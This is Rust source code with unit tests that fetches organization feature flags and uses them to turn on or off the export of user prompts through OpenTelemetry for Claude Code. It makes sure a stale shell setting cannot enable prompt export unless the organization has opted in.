pub fn fetch_org_features(config: &TokamakConfig) -> OrgFeatures {
    let Some((url, headers)) = org_features_request(config) else {
        return OrgFeatures::default();
    };
    match crate::http::shared_get(&url, headers, Some(ORG_FEATURES_TIMEOUT)).as_ref() {
        Ok(response) if response.ok() => {
            let body = response.json_or_empty();
            let flag = |name: &str| {
                body.get("features")
                    .and_then(|f| f.get(name))
                    .and_then(Value::as_bool)
                    .unwrap_or(false)
            };
            OrgFeatures {
                prompt_summaries: flag(PROMPT_SUMMARIES_FEATURE),
                data_capture: flag(DATA_CAPTURE_FEATURE),
            }
        }
        _ => OrgFeatures::default(),
    }
}

/// Ask the server whether the active organization opted into prompt
/// summaries (see [`fetch_org_features`]).
pub fn fetch_prompt_capture_enabled(config: &TokamakConfig) -> bool {
    fetch_org_features(config).prompt_summaries
}

/// Apply the organization's prompt-summaries decision to a Claude env plan:
/// ON exports the prompt body on `user_prompt` telemetry records
/// (OTEL_LOG_USER_PROMPTS=1); OFF makes sure a stale shell value cannot turn
/// it on behind the organization's back.
pub fn apply_prompt_capture(plan: &mut ClaudeEnvPlan, enabled: bool) {
    if enabled && plan.env.contains_key("CLAUDE_CODE_ENABLE_TELEMETRY") {
        plan.env
            .insert("OTEL_LOG_USER_PROMPTS".to_string(), "1".to_string());
        plan.unset_env.retain(|k| k != "OTEL_LOG_USER_PROMPTS");
    } else {
        plan.env.shift_remove("OTEL_LOG_USER_PROMPTS");
        if !plan.unset_env.iter().any(|k| k == "OTEL_LOG_USER_PROMPTS") {
            plan.unset_env.push("OTEL_LOG_USER_PROMPTS".to_string());
        }
    }
}

#[cfg(test)]
mod prompt_capture_tests {
    use super::*;

    fn plan_with_telemetry() -> ClaudeEnvPlan {
        let mut env = IndexMap::new();
        env.insert("CLAUDE_CODE_ENABLE_TELEMETRY".to_string(), "1".to_string());
        ClaudeEnvPlan {
            mode: ClaudeMode::TokamakModels,
            env,
            claude_settings_env: IndexMap::new(),
            unset_env: vec!["OTEL_LOG_USER_PROMPTS".to_string()],
            models: None,
            context_window: None,
            compact_pct: None,
            context_source: ClaudeContextSource::None,
            claude_settings: None,
        }
    }

    #[test]
    fn on_exports_prompts_and_stops_unsetting_the_key() {
        let mut plan = plan_with_telemetry();
        apply_prompt_capture(&mut plan, true);
        assert_eq!(
            plan.env.get("OTEL_LOG_USER_PROMPTS").map(String::as_str),
            Some("1")
        );
        assert!(!plan.unset_env.iter().any(|k| k == "OTEL_LOG_USER_PROMPTS"));
    }

    #[test]
    fn off_removes_the_key_and_unsets_a_stale_shell_value() {
        let mut plan = plan_with_telemetry();
        plan.env
            .insert("OTEL_LOG_USER_PROMPTS".to_string(), "1".to_string());
        plan.unset_env.clear();
        apply_prompt_capture(&mut plan, false);
        assert!(!plan.env.contains_key("OTEL_LOG_USER_PROMPTS"));
        assert_eq!(
            plan.unset_env
                .iter()
                .filter(|k| *k == "OTEL_LOG_USER_PROMPTS")
                .count(),
            1
        );
    }

    #[test]
    fn on_without_telemetry_never_exports_prompts() {
        let mut plan = plan_with_telemetry();
        plan.env.shift_remove("CLAUDE_CODE_ENABLE_TELEMETRY");
        apply_prompt_capture(&mut plan, true);
        assert!(!plan.env.contains_key("OTEL_LOG_USER_PROMPTS"));
    }

    #[test]
    fn the_otel_key_list_covers_the_prompt_switch_for_native_stripping() {
        assert!(CLAUDE_OTEL_ENV_KEYS.contains(&"OTEL_LOG_USER_PROMPTS"));
    }

    #[test]
    fn capture_probe_is_off_without_credentials() {
        let config = TokamakConfig::default();
        assert!(!fetch_prompt_capture_enabled(&config));
        assert_eq!(fetch_org_features(&config), OrgFeatures::default());
    }
}
